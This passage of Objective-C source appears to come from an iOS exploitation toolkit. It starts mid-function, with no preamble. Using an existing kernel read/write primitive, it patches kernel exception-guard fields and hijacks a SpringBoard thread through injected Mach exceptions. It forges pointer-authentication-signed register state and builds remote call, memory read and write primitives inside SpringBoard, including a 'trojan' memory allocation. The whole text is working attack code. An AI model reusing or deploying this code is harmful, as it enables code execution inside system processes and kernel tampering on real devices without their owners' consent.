            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, NULL,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker issues AST_GUARD only after the exception action is live;
    // the validated exception message is the authoritative completion proof.
    injectionPatched = YES;
    RCLog(logger, @"RC DUO INJECT ast=0x%x code=0x%016llx state=issued",
          RCASTGuard, guardCode);

    if (!RCWaitException(exceptionPort, &firstException, 10000,
                         &operationError, @"SpringBoard EXC_GUARD")) {
        goto cleanup;
    }
    firstExceptionReceived = YES;
    if (!RCExceptionIsInjectedGuard(&firstException, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:
            @"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx",
            firstException.exception,
            firstException.codeCount ? firstException.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO,
                                  &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    RCLog(logger,
        @"RC DUO TRAP exception=%u pc=0x%016llx lr=0x%016llx sp=0x%016llx flags=0x%x",
        firstException.exception, firstException.state.pc,
        firstException.state.lr, firstException.state.sp,
        firstException.state.flags);
    if (!targetNoPtrauthEnabled ||
        !(firstException.state.flags & RCArmThreadState64NoPtrauth) ||
        !firstException.state.pc ||
        firstException.state.pc > kDuoUserVAMask ||
        !firstException.state.sp ||
        firstException.state.sp > kDuoUserVAMask) {
        operationError = RCError(168, [NSString stringWithFormat:
            @"target did not deliver canonical NO_PTRAUTH state: pc=0x%016llx sp=0x%016llx flags=0x%x",
            firstException.state.pc, firstException.state.sp,
            firstException.state.flags]);
        goto cleanup;
    }

    RCDuoThreadState callState = firstException.state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauthDispatch =
        (callState.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauthDispatch) {
        signedPC = targetGetpid;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(
                &pacSigner, targetGetpid, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR,
                &operationError)) goto cleanup;
    }
    callState.flags &= ~(RCArmThreadState64IBSignedLR |
                         RCArmThreadState64KernelSignedPC |
                         RCArmThreadState64KernelSignedLR);
    callState.pc = signedPC;
    callState.lr = signedLR;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"dispatch", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO DISPATCH mode=%@ pc=0x%016llx lr=0x%016llx post_trap_krw=options-clear",
          noPtrauthDispatch ? @"no-ptrauth" : @"signed",
          signedPC, signedLR);
    memset(callState.x, 0, 8 * sizeof(callState.x[0]));
    if (!RCReplyException(&firstException, &callState, &operationError,
                          @"SpringBoard getpid")) goto cleanup;
    firstExceptionReplied = YES;

    // Once execution has been dispatched, this port must remain actively
    // serviced until the target parks at the return sentinel.
    if (!RCWaitException(exceptionPort, &returnException,
                         15000,
                         &operationError, @"SpringBoard getpid return")) {
        goto cleanup;
    }
    returnExceptionReceived = YES;
    pid_t observedPID = (pid_t)returnException.state.x[0];
    BOOL validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
        returnException.codeCount >= 2 && returnException.code[1] == 0x401;
    RCLog(logger,
        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL overlayPassed = (!runOverlay && !scopedHandler);
    RCDuoThreadState phaseOriginalState = firstException.state;
    if (scopedHandler && validReturnTrap && observedPID == springBoardPID) {
        overlayPassed = EagleTerminusRunScopedBridge(
            &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
            &returnException, &pendingActive, observedPID, scopedHandler,
            logger, &operationError);
    } else if (runOverlay && validReturnTrap && observedPID == springBoardPID) {
        overlayPassed = RCDuoRunOverlay(
            &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
            &returnException, &pendingActive, progress, logger,
            &operationError);
    } else if ((runOverlay || scopedHandler) && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, springBoardPID]);
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, springBoardPID);

    if (observedPID != springBoardPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            springBoardPID]);
        goto cleanup;
    }
    if ((runOverlay || scopedHandler) && !overlayPassed) {
        if (!operationError)
            operationError = RCError(167, @"Duo RemoteCall scoped operation failed");
        goto cleanup;
    }
    if (remotePID) *remotePID = observedPID;
    RCLog(logger,
        @"RC DUO PASS function=%@ pid=%d thread=0x%016llx restore=state,fields,task-guard handler=retained replaceable_same_boot=1",
        runOverlay ? @"remote-call" : @"getpid", observedPID, targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, originalMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, originalCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // thread_set_exception_ports may replace and retire the captured threads_ro
    // allocation.  Never write targetTro+exc_actions after helper completion;
    // retain the live receive right until reboot instead.
    if (actionsMayBeInstalled) {
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            180000, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            RCLog(logger,
                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
        }
    }
    if (cleanupUncertainOut) {
        *cleanupUncertainOut = targetParked || injectionPatched ||
            guardPatched || guardFieldsPatched || !dummyMutexSafe;
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

static BOOL RCRunDuoRemoteCall(BOOL runOverlay,
                               void (^progress)(NSInteger),
                               pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    return RCRunDuoRemoteCallInternal(runOverlay, nil, NULL, progress,
                                      remotePID, logger, error);
}

BOOL krw_duo_remotecall_getpid(pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    return RCRunDuoRemoteCall(NO, nil, remotePID, logger, error);
}

BOOL krw_duo_remote_call(void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(YES, progress, NULL, logger, error);
}

BOOL EagleTerminusDuoScopedDispatch(
    EagleTerminusDuoScopedContext *context,
    uint64_t function,
    const uint64_t *arguments,
    NSUInteger argumentCount,
    const uint64_t *calleeSavedData,
    NSUInteger calleeSavedCount,
    uint32_t timeoutMs,
    uint64_t *result,
    NSError **error,
    NSString *label) {
    if (!context || !context->pendingActive || !*context->pendingActive ||
        !function || argumentCount > 8 || calleeSavedCount > 10) {
        if (error) *error = RCError(160, @"invalid Duo scoped dispatch");
        return NO;
    }
    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            context->signer, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    RCDuoThreadState state = context->pending->state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauth = (state.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauth) {
        signedPC = targetFunction;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(context->signer, targetFunction, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR, error)) {
            return NO;
        }
    }
    state.flags &= ~(RCArmThreadState64IBSignedLR |
                     RCArmThreadState64KernelSignedPC |
                     RCArmThreadState64KernelSignedLR);
    state.pc = signedPC;
    state.lr = signedLR;
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger i = 0; i < argumentCount; ++i) state.x[i] = arguments[i];
    for (NSUInteger i = 0; i < calleeSavedCount; ++i) state.x[19 + i] = calleeSavedData[i];

    if (!RCPrepareCrossProcessExceptionReply(
            context->targetThread, context->targetOriginalOptions, label,
            context->logger, error) ||
        !RCReplyException(context->pending, &state, error, label)) {
        return NO;
    }
    *context->pendingActive = NO;

    uint32_t waitMs = timeoutMs < 1000 ? 1000 : (timeoutMs > 12000 ? 12000 : timeoutMs);
    RCDuoExceptionMessage next = {0};
    if (!RCWaitException(context->exceptionPort, &next, waitMs, error, label)) {
        return NO;
    }
    *context->pending = next;
    *context->pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 &&
        next.code[1] == UINT64_C(0x401);
    if (!valid) {
        if (error) *error = RCError(161, [NSString stringWithFormat:
            @"remote call %@ faulted at exception=%u code1=0x%016llx",
            label, next.exception, next.codeCount >= 2 ? next.code[1] : 0]);
        return NO;
    }
    if (result) *result = next.state.x[0];
    return YES;
}

uint64_t EagleTerminusDuoScopedTranslateSelector(
    EagleTerminusDuoScopedContext *context,
    const char *name) {
    if (!context || !context->signer || !name || !name[0]) return 0;
    return RCDuoSelector(context->signer, name);
}

typedef struct {
    EagleTerminusDuoScopedContext *duo;
    NSError *lastError;
} EagleDuoAtomicReadAdapter;

static bool EagleDuoAtomicCallCallback(
    void *raw, uint64_t function, const uint64_t *arguments,
    size_t argumentCount, uint64_t *result) {
    EagleDuoAtomicReadAdapter *adapter = raw;
    NSError *err = nil;
    BOOL ok = EagleTerminusDuoScopedDispatch(
        adapter->duo, function, arguments, argumentCount, NULL, 0, 5000,
        result, &err, @"atomic-read");
    if (!ok) adapter->lastError = err;
    return ok;
}

BOOL EagleTerminusDuoScopedRead(
    EagleTerminusDuoScopedContext *context,
    uint64_t source,
    void *destination,
    size_t length,
    NSError **error) {
    if (!context || !source || !destination || !length) {
        if (error) *error = RCError(162, @"invalid Duo remote read arguments");
        return NO;
    }
    EagleDuoAtomicReadAdapter adapter = {.duo = context};
    EagleTerminusAtomicReadTransport transport = {
        .call = EagleDuoAtomicCallCallback,
        .context = &adapter,
        .mallocFunction = context->mallocFn,
        .freeFunction = context->freeFn,
        .memsetFunction = context->memsetFn,
        .memcpyFunction = context->memcpyFn,
        .atomicAdd64Function = context->atomicAdd64Fn,
    };
    uint8_t *out = destination;
    size_t offset = 0;
    while (offset < length) {
        size_t chunk = length - offset;
        if (chunk > 4096) chunk = 4096;
        EagleTerminusAtomicReadStatus st = EagleTerminusAtomicRead(
            &transport, source + offset, out + offset, chunk);
        if (st != EagleTerminusAtomicReadOK) {
            if (error) *error = adapter.lastError ?: RCError(162,
                [NSString stringWithFormat:@"Duo atomic read failed: %d", (int)st]);
            return NO;
        }
        offset += chunk;
    }
    return YES;
}

BOOL EagleTerminusDuoScopedWrite(
    EagleTerminusDuoScopedContext *context,
    uint64_t destination,
    const void *source,
    size_t length,
    NSError **error) {
    if (!context || !destination || !source || !length ||
        !context->stageBuffer || context->stageCapacity < 80) {
        if (error) *error = RCError(163, @"invalid Duo remote write arguments");
        return NO;
    }
    const uint8_t *bytes = source;
    size_t offset = 0;
    size_t maxChunk = (context->stageCapacity / 80) * 80;
    if (maxChunk == 0) maxChunk = 80;
    while (offset < length) {
        size_t chunk = length - offset;
        if (chunk > maxChunk) chunk = maxChunk;
        size_t spills = (chunk + 79) / 80;
        for (size_t s = 0; s < spills; ++s) {
            uint64_t regs[10] = {0};
            size_t rem = chunk - s * 80;
            if (rem > 80) rem = 80;
            memcpy(regs, bytes + offset + s * 80, rem);
            uint64_t stageAddr = context->stageBuffer + s * 80;
            if (!EagleTerminusDuoScopedDispatch(
                    context, context->setjmpFn, &stageAddr, 1, regs, 10, 5000,
                    NULL, error, @"write-spill")) {
                return NO;
            }
        }
        uint64_t copyArgs[3] = {destination + offset, context->stageBuffer, chunk};
        uint64_t copied = 0;
        if (!EagleTerminusDuoScopedDispatch(
                context, context->memcpyFn, copyArgs, 3, NULL, 0, 5000,
                &copied, error, @"write-memcpy") ||
            copied != destination + offset) {
            if (error && !*error) *error = RCError(163, @"Duo remote memcpy failed");
            return NO;
        }
        offset += chunk;
    }
    return YES;
}

pid_t EagleTerminusDuoScopedPID(const EagleTerminusDuoScopedContext *context) {
    return context ? context->pid : -1;
}

uint64_t EagleTerminusDuoScopedTrojanMemory(
    const EagleTerminusDuoScopedContext *context) {
    return context ? context->trojanMem : 0;
}

static BOOL EagleTerminusRunScopedBridge(
    RCDuoPACSigner *signer,
    uint64_t targetThread,
    uint64_t targetOriginalOptions,
    mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending,
    BOOL *pendingActive,
    pid_t pid,
    EagleTerminusDuoScopedHandler handler,
    krw_log_block_t logger,
    NSError **error) {
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t freeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "free");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t memcpyFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcpy");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t atomicAdd64Fn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "OSAtomicAdd64");
    if (!mallocFn || !freeFn || !memsetFn || !memcpyFn || !setjmpFn || !atomicAdd64Fn) {
        if (error) *error = RCError(164, @"shared-cache memory helpers unavailable");
        return NO;
    }

    EagleTerminusDuoScopedContext ctx = {
        .signer = signer,
        .targetThread = targetThread,
        .targetOriginalOptions = targetOriginalOptions,
        .exceptionPort = exceptionPort,
        .pending = pending,
        .pendingActive = pendingActive,
        .logger = logger,
        .pid = pid,
        .stageCapacity = 4096,
        .mallocFn = mallocFn,
        .freeFn = freeFn,
        .memsetFn = memsetFn,
        .memcpyFn = memcpyFn,
        .setjmpFn = setjmpFn,
        .atomicAdd64Fn = atomicAdd64Fn,
    };

    const uint64_t trojanAllocSize = 0x1080;
    uint64_t allocArg = trojanAllocSize;
    if (!EagleTerminusDuoScopedDispatch(
            &ctx, mallocFn, &allocArg, 1, NULL, 0, 5000, &ctx.trojanBase,
            error, @"trojan-malloc") || !ctx.trojanBase) {
        return NO;
    }
    uint64_t stageArg = ctx.stageCapacity + 128;
    if (!EagleTerminusDuoScopedDispatch(
            &ctx, mallocFn, &stageArg, 1, NULL, 0, 5000, &ctx.stageBuffer,
            error, @"stage-malloc") || !ctx.stageBuffer) {
        if (*pendingActive) {
            (void)EagleTerminusDuoScopedDispatch(
                &ctx, freeFn, &ctx.trojanBase, 1, NULL, 0, 3000, NULL, NULL,
                @"trojan-free-abort");
        }
        return NO;
    }
    uint64_t zeroArgs[3] = {ctx.trojanBase, 0, trojanAllocSize};
    if (!EagleTerminusDuoScopedDispatch(
            &ctx, memsetFn, zeroArgs, 3, NULL, 0, 5000, NULL, error,
            @"trojan-zero")) {
        if (*pendingActive) {
            (void)EagleTerminusDuoScopedDispatch(
                &ctx, freeFn, &ctx.stageBuffer, 1, NULL, 0, 3000, NULL, NULL,
                @"stage-free-abort");
            (void)EagleTerminusDuoScopedDispatch(
                &ctx, freeFn, &ctx.trojanBase, 1, NULL, 0, 3000, NULL, NULL,
                @"trojan-free-abort");
        }
        return NO;
    }
    // Reserve +0x40 bytes before trojanMem so CAMetalDrawable dirtyRect helpers
    // accessing (trojanMem - 0x20) stay 16-byte aligned inside owned memory.
    ctx.trojanMem = (ctx.trojanBase + 0x4fULL) & ~0xfULL;

    BOOL ran = handler(&ctx, error);

    if (*pendingActive) {
        (void)EagleTerminusDuoScopedDispatch(
            &ctx, freeFn, &ctx.stageBuffer, 1, NULL, 0, 3000, NULL, NULL,
            @"stage-free");
        (void)EagleTerminusDuoScopedDispatch(
            &ctx, freeFn, &ctx.trojanBase, 1, NULL, 0, 3000, NULL, NULL,
            @"trojan-free");
    }
    return ran;
}

BOOL EagleTerminusDuoRunScopedTransaction(
    EagleTerminusDuoScopedHandler handler,
    krw_log_block_t logger,
    BOOL *cleanupUncertainOut,
    NSError **error) {
    if (cleanupUncertainOut) *cleanupUncertainOut = NO;
    if (!handler) {
        if (error) *error = RCError(160, @"missing Duo scoped handler");
        return NO;
    }
    static pthread_mutex_t gDuoScopedLock = PTHREAD_MUTEX_INITIALIZER;
    if (pthread_mutex_trylock(&gDuoScopedLock) != 0) {
        if (error) *error = RCError(68, @"another Duo RemoteCall transaction is active");
        return NO;
    }
    if (!eagle_rc_lease_begin_operation()) {
        pthread_mutex_unlock(&gDuoScopedLock);
        if (error) *error = RCError(68, @"native operation lease is busy or quarantined");
        return NO;
    }

    RCDuoWorkerIO io = {.fd = -1};
    NSError *localError = nil;
    BOOL connected = RCDuoWorkerIOStartSocketPair(&io, &localError);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &localError);
    BOOL uncertain = NO;
    BOOL passed = NO;
    if (attached) {
        passed = RCRunDuoRemoteCallInternal(
            NO, handler, &uncertain, nil, NULL, logger, &localError);
        krw_duo_detach_worker_io();
    }
    BOOL workerQuarantined = krw_duo_worker_io_quarantined();
    if (io.fd >= 0 && !workerQuarantined) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (workerQuarantined) uncertain = YES;
    if (uncertain) {
        eagle_rc_lease_quarantine();
    }
    if (cleanupUncertainOut) *cleanupUncertainOut = uncertain;
    eagle_rc_lease_end_operation();
    pthread_mutex_unlock(&gDuoScopedLock);
    if (!passed && error) *error = localError;
    return passed;
}

#pragma clang diagnostic pop
